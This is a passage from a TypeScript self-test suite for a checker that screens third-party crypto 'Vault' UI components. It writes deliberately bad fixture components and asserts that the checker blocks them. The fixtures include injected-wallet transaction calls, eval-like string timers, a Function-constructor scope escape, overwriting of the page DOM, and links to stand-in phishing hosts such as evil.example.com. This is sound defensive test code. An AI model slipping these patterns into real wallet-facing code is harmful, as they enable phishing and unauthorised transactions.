  void window.BinanceChain.request({ method: "eth_sendTransaction", params: [] });
  window.dispatchEvent(new Event("eip6963:requestProvider"));
  void provider;
  void createWalletClient;
  void custom;
  void privateKeyToAccount;
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  const walletBypassCheck = runVaultCheck(walletBypassSlug, { silent: true });
  assertRule("injected wallet providers and signing/transaction RPC methods are blocked", walletBypassCheck, "forbidden-api/direct-window-ethereum", "blocking");
  assertRule("wallet-client and account signing utilities are blocked", walletBypassCheck, "imports-and-dependencies/forbidden-import", "blocking");

  const evalEscapeSlug = `${FIXTURE_PREFIX}-eval-escape`;
  writeVault(evalEscapeSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  setTimeout("alert(1)", 0);
  const fn = (async () => undefined).constructor("return globalThis");
  void fn;
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  const evalEscapeCheck = runVaultCheck(evalEscapeSlug, { silent: true });
  assertRule("string timers are blocked as eval-like execution", evalEscapeCheck, "forbidden-api/eval", "blocking");
  assertRule("constructor-based scope escapes are blocked", evalEscapeCheck, "forbidden-api/function-constructor", "blocking");

  const domOverwriteSlug = `${FIXTURE_PREFIX}-dom-overwrite`;
  writeVault(domOverwriteSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  document.open();
  document.body.innerHTML = "<h1>Claim</h1>";
  document.close();
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  const domOverwriteCheck = runVaultCheck(domOverwriteSlug, { silent: true });
  assertRule("document open and direct HTML replacement are blocked", domOverwriteCheck, "forbidden-api/script", "blocking");
  assertRule("direct document access is blocked as browser-global escape", domOverwriteCheck, "forbidden-api/browser-global-escape", "blocking");

  const documentWriteSlug = `${FIXTURE_PREFIX}-document-write`;
  writeVault(documentWriteSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  document.writeln("<div>unsafe</div>");
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  assertRule("document.write and document.writeln are blocked as script injection", runVaultCheck(documentWriteSlug, { silent: true }), "forbidden-api/script", "blocking");

  const messageListenerSlug = `${FIXTURE_PREFIX}-message-listener`;
  writeVault(messageListenerSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  window.addEventListener("message", () => undefined);
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  assertRule("postMessage listeners are blocked", runVaultCheck(messageListenerSlug, { silent: true }), "forbidden-api/cross-context-messaging", "blocking");

  const symlinkSlug = `${FIXTURE_PREFIX}-symlink`;
  writeVault(symlinkSlug);
  fs.symlinkSync("Component.tsx", path.join(ROOT, "src", "vaults", symlinkSlug, "Alias.tsx"));
  assertRule("symlinks inside Vault folders are blocked", runVaultCheck(symlinkSlug, { silent: true }), "forbidden-files/symlink", "blocking");

  const sdkImportSlug = `${FIXTURE_PREFIX}-sdk-import`;
  writeVault(sdkImportSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { createSdk } from "@partner/runtime-sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  void createSdk;
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  assertRule("external sdk packages are blocked", runVaultCheck(sdkImportSlug, { silent: true }), "imports-and-dependencies/external-sdk-package", "blocking");

  const deepSharedImportSlug = `${FIXTURE_PREFIX}-deep-runtime-import`;
  writeVault(deepSharedImportSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { formatTokenAmount } from "@/src/sdk/format";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  void formatTokenAmount;
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  assertRule("shared runtime deep imports are blocked before Workbench build", runVaultCheck(deepSharedImportSlug, { silent: true }), "imports-and-dependencies/deep-shared-runtime-import", "blocking");

  const unreviewedImportSlug = `${FIXTURE_PREFIX}-unreviewed-import`;
  writeVault(unreviewedImportSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { format } from "date-fns";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  void format;
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  assertRule("unreviewed imports are blocking to match Workbench intake", runVaultCheck(unreviewedImportSlug, { silent: true }), "imports-and-dependencies/unreviewed-import", "blocking");

  const dynamicImportSlug = `${FIXTURE_PREFIX}-dynamic-import`;
  writeVault(dynamicImportSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  const moduleName = "./VaultABI";
  void import(moduleName);
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  assertRule("dynamic imports with expression specifiers are blocked", runVaultCheck(dynamicImportSlug, { silent: true }), "imports-and-dependencies/dynamic-import", "blocking");

  const refetchMinimumSlug = `${FIXTURE_PREFIX}-refetch-minimum`;
  writeVault(refetchMinimumSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  const queryOptions = { refetchInterval: 5000 };
  void queryOptions;
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  assertNoRule("refetchInterval 5000ms is not treated as too fast", runVaultCheck(refetchMinimumSlug, { silent: true }), "performance/refetch-too-fast", "blocking");

  const refetchFastSlug = `${FIXTURE_PREFIX}-refetch-fast`;
  writeVault(refetchFastSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  const queryOptions = { refetchInterval: 4999 };
  void queryOptions;
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  assertRule("refetchInterval below 5000ms is blocked", runVaultCheck(refetchFastSlug, { silent: true }), "performance/refetch-too-fast", "blocking");

  const navigationSlug = `${FIXTURE_PREFIX}-navigation`;
  writeVault(navigationSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return <a href="https://evil.example.com/claim">{i18n.t("title")}</a>;
}
`,
  });
  assertRule("arbitrary external navigation is blocked", runVaultCheck(navigationSlug, { silent: true }), "navigation-policy/unapproved-external-navigation", "blocking");

  const explorerNavigationSlug = `${FIXTURE_PREFIX}-explorer-navigation`;
  writeVault(explorerNavigationSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return <a href="https://bscscan.com/address/0x55d398326f99059fF775485246999027B3197955">{i18n.t("title")}</a>;
}
`,
  });
  const explorerNavigationCheck = runVaultCheck(explorerNavigationSlug, { silent: true });
  assert.equal(explorerNavigationCheck.issues.some((item) => item.ruleId === "navigation-policy/unapproved-external-navigation"), false);
  assertRule("hardcoded explorer URLs are still undeclared external URLs", explorerNavigationCheck, "endpoint-policy/undeclared-url", "blocking");

  const xLinkSlug = `${FIXTURE_PREFIX}-x-link`;
  writeVault(xLinkSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return (
    <div>
      <a href="https://x.com/flapofficial" target="_blank" rel="noopener noreferrer">{i18n.t("title")}</a>
      <a href="https://www.x.com/flapofficial" rel="noreferrer">{i18n.t("title")}</a>
    </div>
  );
}
`,
  });
  const xLinkCheck = runVaultCheck(xLinkSlug, { silent: true });
  assertNoRule("x.com external links pass navigation policy", xLinkCheck, "navigation-policy/unapproved-external-navigation", "blocking");
  assertNoRule("x.com external links are allowlisted URLs", xLinkCheck, "endpoint-policy/undeclared-url", "blocking");

  const xLookalikeSlug = `${FIXTURE_PREFIX}-x-lookalike`;
  writeVault(xLookalikeSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return <a href="https://evilx.com/phish">{i18n.t("title")}</a>;
}
`,
  });
  assertRule("x.com lookalike domains are still blocked", runVaultCheck(xLookalikeSlug, { silent: true }), "navigation-policy/unapproved-external-navigation", "blocking");

  const xFetchSlug = `${FIXTURE_PREFIX}-x-fetch`;
  writeVault(xFetchSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  void fetch("https://x.com/api/data");
  return <div>{i18n.t("title")}</div>;
}
`,
  });
  assertRule("x.com is a link allowlist only, not a fetch endpoint", runVaultCheck(xFetchSlug, { silent: true }), "endpoint-policy/direct-fetch", "blocking");
  passed.push("x.com is allowlisted for external links but not for data fetches");

  const externalLinkOkSlug = `${FIXTURE_PREFIX}-external-link-ok`;
  writeVault(externalLinkOkSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { ExternalLink } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return <ExternalLink url="https://third-party-dapp.example/vault">{i18n.t("title")}</ExternalLink>;
}
`,
  });
  const externalLinkOkCheck = runVaultCheck(externalLinkOkSlug, { silent: true });
  assertNoRule("ExternalLink static HTTPS destination is an approved link", externalLinkOkCheck, "endpoint-policy/undeclared-url", "blocking");
  assertNoRule("ExternalLink static HTTPS destination is not an invalid link", externalLinkOkCheck, "navigation-policy/invalid-external-link", "blocking");
  assertRule("ExternalLink destination is an info manual-review item, not blocking", externalLinkOkCheck, "manual-review/external-link", "info");
  assert.equal(
    externalLinkOkCheck.review?.externalLinks?.some((item) => item.url === "https://third-party-dapp.example/vault"),
    true,
    "ExternalLink destination must be listed in review.externalLinks for Workbench",
  );
  passed.push("ExternalLink destinations are listed for Workbench human review as non-blocking info items");

  const externalLinkI18nSlug = `${FIXTURE_PREFIX}-external-link-i18n`;
  writeVault(externalLinkI18nSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { ExternalLink } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return <ExternalLink url={i18n.t("telegramUrl")}>{i18n.t("title")}</ExternalLink>;
}
`,
    i18n: {
      en: { title: "Selftest", telegramUrl: "https://t.me/huaerjie8888", unusedUrl: "https://undeclared.example/resource" },
      zh: { title: "Selftest", telegramUrl: "https://t.me/huaerjie8888", unusedUrl: "https://undeclared.example/resource" },
    },
  });
  const externalLinkI18nCheck = runVaultCheck(externalLinkI18nSlug, { silent: true });
  assert.equal(
    externalLinkI18nCheck.issues.some((item) => item.ruleId === "endpoint-policy/undeclared-url" && item.message.includes("huaerjie8888")),
    false,
    "ExternalLink destination stored in i18n must not be treated as an endpoint",
  );
  assert.equal(
    externalLinkI18nCheck.issues.some((item) => item.ruleId === "endpoint-policy/undeclared-url" && item.message.includes("undeclared.example")),
    true,
    "unreferenced i18n URLs must remain blocked",
  );
  passed.push("ExternalLink destinations stored in i18n are not treated as undeclared endpoints");

  const externalLinkDynamicSlug = `${FIXTURE_PREFIX}-external-link-dynamic`;
  writeVault(externalLinkDynamicSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { ExternalLink } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { context, i18n } = useFlapSdk();
  const baseUrl = "https://third-party-dapp.example";
  const targetUrl = \`\${baseUrl}/vault/\${context.tokenAddress}\`;
  return <ExternalLink url={targetUrl}>{i18n.t("title")}</ExternalLink>;
}
`,
  });
  const externalLinkDynamicCheck = runVaultCheck(externalLinkDynamicSlug, { silent: true });
  assertNoRule("ExternalLink with a dynamic url is allowed behind the runtime risk prompt", externalLinkDynamicCheck, "navigation-policy/invalid-external-link", "blocking");
  assertNoRule("ExternalLink dynamic url source is not treated as an endpoint", externalLinkDynamicCheck, "endpoint-policy/undeclared-url", "blocking");

  const externalLinkHttpSlug = `${FIXTURE_PREFIX}-external-link-http`;
  writeVault(externalLinkHttpSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { ExternalLink } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return <ExternalLink url="http://third-party-dapp.example">{i18n.t("title")}</ExternalLink>;
}
`,
  });
  const externalLinkHttpCheck = runVaultCheck(externalLinkHttpSlug, { silent: true });
  assertNoRule("ExternalLink with a non-HTTPS static url is left to the runtime guard", externalLinkHttpCheck, "navigation-policy/invalid-external-link", "blocking");

  const rawExternalAnchorSlug = `${FIXTURE_PREFIX}-raw-external-anchor`;
  writeVault(rawExternalAnchorSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return <a href="https://third-party-dapp.example/vault">{i18n.t("title")}</a>;
}
`,
  });
  assertRule("raw external anchors are still blocked and must use ExternalLink", runVaultCheck(rawExternalAnchorSlug, { silent: true }), "navigation-policy/unapproved-external-navigation", "blocking");
  passed.push("non-allowlisted external links must use the ExternalLink component");

  const contractBoundarySlug = `${FIXTURE_PREFIX}-contract-boundary`;
  writeVault(contractBoundarySlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const sdk = useFlapSdk();
  const routerAddress = "0x9000000000000000000000000000000000000009";
  void sdk.readContract({
    contract: "router",
    address: routerAddress,
    abi: [],
    functionName: "swapExactTokensForTokens",
  });
  return <div>{sdk.i18n.t("title")}</div>;
}
`,
  });
  const contractBoundaryCheck = runVaultCheck(contractBoundarySlug, { silent: true });
  assertRule("non-vault token nft contract labels are blocked", contractBoundaryCheck, "contract-boundary/disallowed-contract-label", "blocking");
  assertRule("undeclared fixed contract addresses are blocked", contractBoundaryCheck, "contract-boundary/undeclared-contract-address", "blocking");

  const operatorMethodSlug = `${FIXTURE_PREFIX}-operator-method`;
  writeVault(operatorMethodSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const sdk = useFlapSdk();
  void sdk.simulateContract({
    contract: "vault",
    address: sdk.context.vaultAddress,
    abi: [],
    functionName: "setSplit",
    args: [5000],
  });
  return <div>{sdk.i18n.t("title")}</div>;
}
`,
  });
  assertRule("operator config methods are blocked from Vault UI", runVaultCheck(operatorMethodSlug, { silent: true }), "contract-boundary/operator-method-exposed", "blocking");

  const vaultProxyActionSlug = `${FIXTURE_PREFIX}-vault-proxy-action`;
  writeVault(vaultProxyActionSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const sdk = useFlapSdk();
  void sdk.simulateContract({
    contract: "vault",
    address: sdk.context.vaultAddress,
    abi: [],
    functionName: "resolveDividend",
  });
  void sdk.simulateContract({
    contract: "vault",
    address: sdk.context.vaultAddress,
    abi: [],
    functionName: "swapAndDeposit",
  });
  return <div>{sdk.i18n.t("title")}</div>;
}
`,
  });
  assertNoRule("Vault user-facing proxy actions stay allowed", runVaultCheck(vaultProxyActionSlug, { silent: true }), "contract-boundary/operator-method-exposed", "blocking");

  const derivedTokenAddressSlug = `${FIXTURE_PREFIX}-derived-token-address`;
  writeVault(derivedTokenAddressSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { erc20Abi, useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const sdk = useFlapSdk();
  const subTokenAddress = "not-a-static-address" as unknown as \`0x\${string}\`;
  void sdk.readContract({
    contract: "token",
    address: subTokenAddress,
    abi: erc20Abi,
    functionName: "symbol",
  });
  return <div>{sdk.i18n.t("title")}</div>;
}
`,
  });
  assertRule("generic subTokenAddress sources are blocked like Workbench", runVaultCheck(derivedTokenAddressSlug, { silent: true }), "contract-boundary/undeclared-contract-address", "blocking");

  const contractEventMethodSlug = `${FIXTURE_PREFIX}-contract-event-methods`;
  writeVault(contractEventMethodSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { createContractEventFilter, estimateContractGas, getLogs, watchContractEvent } from "viem";

export default function SelftestVault(_props: VaultComponentProps) {
  const sdk = useFlapSdk();
  const rogueLogAddress = "not-a-static-address" as unknown as \`0x\${string}\`;
  void watchContractEvent({ address: rogueLogAddress, abi: [], eventName: "Transfer" });
  void createContractEventFilter({ address: rogueLogAddress, abi: [], eventName: "Transfer" });
  void getLogs({ address: rogueLogAddress });
  void estimateContractGas({ address: rogueLogAddress, abi: [], functionName: "sync" });
  void sdk.getContractEvents({ address: rogueLogAddress, abi: [], eventName: "Transfer", fromBlock: 0n, toBlock: 1n });
  return <div>{sdk.i18n.t("title")}</div>;
}
`,
  });
  const contractEventMethodCheck = runVaultCheck(contractEventMethodSlug, { silent: true });
  for (const methodName of ["watchContractEvent", "createContractEventFilter", "getLogs", "estimateContractGas", "getContractEvents"]) {
    assert.ok(
      contractEventMethodCheck.issues.some((item) => item.ruleId === "contract-boundary/undeclared-contract-address" && item.message.startsWith(`${methodName} address source`)),
      `${methodName} address source should be checked`,
    );
  }
  passed.push("event, log, and gas contract methods are checked for address boundaries");

  const runtimeAddressKeywordSlug = `${FIXTURE_PREFIX}-runtime-address-keywords`;
  writeVault(runtimeAddressKeywordSlug, {
    component: `"use client";

import type { Address, VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const sdk = useFlapSdk();
  const feeVaultAddress = "not-a-static-address" as unknown as Address;
  const wrappedNativeToken = "not-a-static-address" as unknown as Address;
  const nativeToken = "not-a-static-address" as unknown as Address;
  const baseToken = "not-a-static-address" as unknown as Address;
  void sdk.readContract({ contract: "vault", address: feeVaultAddress, abi: [], functionName: "status" });
  void sdk.readContract({ contract: "token", address: wrappedNativeToken, abi: [], functionName: "symbol" });
  void sdk.readContract({ contract: "token", address: nativeToken, abi: [], functionName: "symbol" });
  void sdk.readContract({ contract: "token", address: baseToken, abi: [], functionName: "symbol" });
  void sdk.getContractEvents({ address: sdk.context.vaultAddress, abi: [], eventName: "Updated", fromBlock: 0n, toBlock: 1n });
  return <div>{sdk.i18n.t("title")}</div>;
}
`,
  });
  assertNoRule("runtime fee/native/base token address variables are allowed", runVaultCheck(runtimeAddressKeywordSlug, { silent: true }), "contract-boundary/undeclared-contract-address", "blocking");

  const declaredExternalContractSlug = `${FIXTURE_PREFIX}-declared-external-contract`;
  writeVault(declaredExternalContractSlug, {
    manifest: baseManifest({
      match: {
        bindings: [
          {
            chainId: 56,
            factoryAddress: FACTORY,
            externalContracts: [{ address: EXTERNAL_CONTRACT, label: "Reward distributor" }],
          },
        ],
      },
    }),
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const sdk = useFlapSdk();
  const rewardDistributor = "${EXTERNAL_CONTRACT}" as const;
  void sdk.readContract({
    contract: "rewardDistributor",
    address: rewardDistributor,
    abi: [],
    functionName: "rewardRate",
  });
  return <div>{sdk.i18n.t("title")}</div>;
}
`,
  });
  const declaredExternalContractCheck = runVaultCheck(declaredExternalContractSlug, { silent: true });
  assert.equal(declaredExternalContractCheck.issues.some((item) => item.ruleId === "contract-boundary/undeclared-contract-address"), false);
  assert.equal(declaredExternalContractCheck.issues.some((item) => item.ruleId === "security/hardcoded-address"), false);
  assert.equal(declaredExternalContractCheck.issues.some((item) => item.ruleId === "contract-boundary/disallowed-contract-label"), false);
  passed.push("declared external contract addresses are allowed in SDK contract calls");

  const abiSlug = `${FIXTURE_PREFIX}-abi`;
  writeVault(abiSlug, {
    abi: `export const vaultAbi = [
  { type: "function", name: "approve", stateMutability: "nonpayable", inputs: [], outputs: [] },
] as const;
`,
  });
  assertRule("standard ERC20 ABI names are blocked in VaultABI.ts", runVaultCheck(abiSlug, { silent: true }), "contract-abi/standard-erc20-in-vault-abi", "blocking");

  const humanReadableAbiSlug = `${FIXTURE_PREFIX}-human-readable-abi`;
  writeVault(humanReadableAbiSlug, {
    abi: `export const vaultAbi = [
  "function currentSeasonId() view returns (uint256)",
] as const;
`,
  });
  assertRule("human-readable ABI strings require parseAbi", runVaultCheck(humanReadableAbiSlug, { silent: true }), "contract-abi/human-readable-requires-parse-abi", "blocking");

  const parsedHumanReadableAbiSlug = `${FIXTURE_PREFIX}-parsed-human-readable-abi`;
  writeVault(parsedHumanReadableAbiSlug, {
    abi: `import { parseAbi } from "viem";

export const vaultAbi = parseAbi([
  "function currentSeasonId() view returns (uint256)",
]);
`,
  });
  const parsedHumanReadableAbiCheck = runVaultCheck(parsedHumanReadableAbiSlug, { silent: true });
  assert.equal(parsedHumanReadableAbiCheck.issues.some((item) => item.ruleId === "contract-abi/human-readable-requires-parse-abi"), false);
  passed.push("parseAbi-wrapped human-readable ABI strings are allowed");

  const multiOutputObjectReadSlug = `${FIXTURE_PREFIX}-multi-output-object-read`;
  writeVault(multiOutputObjectReadSlug, {
    abi: `import { parseAbi } from "viem";

export const vaultAbi = parseAbi([
  "function poolInfo() view returns (uint256 currentPool, uint256 totalReceived)",
]);
`,
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { vaultAbi } from "./VaultABI";

interface PoolInfo {
  currentPool: bigint;
  totalReceived: bigint;
}

export default function SelftestVault(_props: VaultComponentProps) {
  const sdk = useFlapSdk();
  void sdk.readContract<PoolInfo>({
    contract: "vault",
    address: sdk.context.vaultAddress,
    abi: vaultAbi,
    functionName: "poolInfo",
  });
  return <div>{sdk.i18n.t("title")}</div>;
}
`,
  });
  assertRule(
    "multi-output contract reads must not use object result types",
    runVaultCheck(multiOutputObjectReadSlug, { silent: true }),
    "contract-abi/multiple-outputs-require-tuple-read",
    "blocking",
  );

  const multiOutputTupleReadSlug = `${FIXTURE_PREFIX}-multi-output-tuple-read`;
  writeVault(multiOutputTupleReadSlug, {
    abi: `import { parseAbi } from "viem";

export const vaultAbi = parseAbi([
  "function poolInfo() view returns (uint256 currentPool, uint256 totalReceived)",
]);
`,
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { vaultAbi } from "./VaultABI";

type PoolInfoTuple = readonly [currentPool: bigint, totalReceived: bigint];

export default function SelftestVault(_props: VaultComponentProps) {
  const sdk = useFlapSdk();
  void sdk.readContract<PoolInfoTuple>({
    contract: "vault",
    address: sdk.context.vaultAddress,
    abi: vaultAbi,
    functionName: "poolInfo",
  });
  return <div>{sdk.i18n.t("title")}</div>;
}
`,
  });
  assertNoRule(
    "multi-output contract reads allow tuple result types",
    runVaultCheck(multiOutputTupleReadSlug, { silent: true }),
    "contract-abi/multiple-outputs-require-tuple-read",
    "blocking",
  );

  const singleTupleObjectReadSlug = `${FIXTURE_PREFIX}-single-tuple-object-read`;
  writeVault(singleTupleObjectReadSlug, {
    abi: `export const vaultAbi = [
  {
    type: "function",
    name: "poolInfo",
    stateMutability: "view",
    inputs: [],
    outputs: [
      {
        name: "",
        type: "tuple",
        components: [
          { name: "currentPool", type: "uint256" },
          { name: "totalReceived", type: "uint256" },
        ],
      },
    ],
  },
] as const;
`,
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import { vaultAbi } from "./VaultABI";

interface PoolInfo {
  currentPool: bigint;
  totalReceived: bigint;
}

export default function SelftestVault(_props: VaultComponentProps) {
  const sdk = useFlapSdk();
  void sdk.readContract<PoolInfo>({
    contract: "vault",
    address: sdk.context.vaultAddress,
    abi: vaultAbi,
    functionName: "poolInfo",
  });
  return <div>{sdk.i18n.t("title")}</div>;
}
`,
  });
  assertNoRule(
    "single tuple object outputs may use object result types",
    runVaultCheck(singleTupleObjectReadSlug, { silent: true }),
    "contract-abi/multiple-outputs-require-tuple-read",
    "blocking",
  );

  const unprovisionedOracleSlug = `${FIXTURE_PREFIX}-oracle-block`;
  writeVault(unprovisionedOracleSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const sdk = useFlapSdk();
  void sdk.readOracle("pyth-qqq-latest-update", { feed: "qqq" });
  return <div>{sdk.i18n.t("title")}</div>;
}
`,
  });
  const unprovisionedOracleCheck = runVaultCheck(unprovisionedOracleSlug, { silent: true });
  assertRule("unprovisioned oracle ids block packaging", unprovisionedOracleCheck, "manual-review/oracle-usage", "blocking");
  assert.ok(
    unprovisionedOracleCheck.review?.oracles?.some((item) => item.oracleId === "pyth-qqq-latest-update" && item.provisioned === false && item.params?.feed === "qqq"),
    "unprovisioned oracle review output includes oracle id and params",
  );
  passed.push("unprovisioned oracle review output includes oracle id and params");

  const builtinOracleSlug = `${FIXTURE_PREFIX}-oracle-builtin`;
  writeVault(builtinOracleSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const sdk = useFlapSdk();
  void sdk.readOracle("example-reward-oracle");
  return <div>{sdk.i18n.t("title")}</div>;
}
`,
  });
  const builtinOracleCheck = runVaultCheck(builtinOracleSlug, { silent: true });
  assertNoRule("built-in runtime oracle ids do not block packaging", builtinOracleCheck, "manual-review/oracle-usage", "blocking");
  assertRule("built-in runtime oracle ids remain visible for manual review", builtinOracleCheck, "manual-review/oracle-usage", "warning");

  const officialPoolOracleSlug = `${FIXTURE_PREFIX}-oracle-v2-pool-reserves`;
  writeVault(officialPoolOracleSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const sdk = useFlapSdk();
  void sdk.readOracle("v2-pool-reserves", { pool: "0x0000000000000000000000000000000000007777" });
  return <div>{sdk.i18n.t("title")}</div>;
}
`,
  });
  const officialPoolOracleCheck = runVaultCheck(officialPoolOracleSlug, { silent: true });
  assertNoRule("official v2 pool reserves oracle id does not block packaging", officialPoolOracleCheck, "manual-review/oracle-usage", "blocking");
  assert.ok(
    officialPoolOracleCheck.review?.oracles?.some(
      (item) =>
        item.oracleId === "v2-pool-reserves" &&
        item.provisioned === true &&
        item.allowedParams?.includes("pool") &&
        item.endpoints?.includes("https://oracle-testnet.taxed.fun/v2-pool-reserves"),
    ),
    "official v2 pool reserves oracle review output includes endpoint and param policy",
  );
  passed.push("official v2 pool reserves oracle review output includes endpoint and param policy");

  const xVerifierOracleSlug = `${FIXTURE_PREFIX}-oracle-x-verifier`;
  writeVault(xVerifierOracleSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const sdk = useFlapSdk();
  void sdk.readOracle("x-verifier", {
    tax_token: "0x0000000000000000000000000000000000007777",
    tweet_id: "2013910026709356660",
  });
  return <div>{sdk.i18n.t("title")}</div>;
}
`,
  });
  const xVerifierOracleCheck = runVaultCheck(xVerifierOracleSlug, { silent: true });
  assertNoRule("x-verifier oracle id does not block packaging", xVerifierOracleCheck, "manual-review/oracle-usage", "blocking");
  assert.ok(
    xVerifierOracleCheck.review?.oracles?.some(
      (item) =>
        item.oracleId === "x-verifier" &&
        item.provisioned === true &&
        item.endpoints?.includes("https://x-verifier.taxvault.info/submit") &&
        item.allowedParams?.includes("tax_token") &&
        item.allowedParams?.includes("tweet_id"),
    ),
    "x-verifier oracle review output includes endpoint and param policy",
  );
  passed.push("x-verifier oracle review output includes endpoint and param policy");

  const registryOracleSlug = `${FIXTURE_PREFIX}-oracle-registry`;
  writeVault(registryOracleSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const sdk = useFlapSdk();
  void sdk.readOracle("reviewed-settlement-oracle", { symbol: "QQQ" });
  return <div>{sdk.i18n.t("title")}</div>;
}
`,
  });
  const originalOracleRegistry = process.env.FLAP_RUNTIME_ORACLE_REGISTRY;
  process.env.FLAP_RUNTIME_ORACLE_REGISTRY = JSON.stringify({
    "reviewed-settlement-oracle": {
      endpoint: "https://oracle.example.com/settlement",
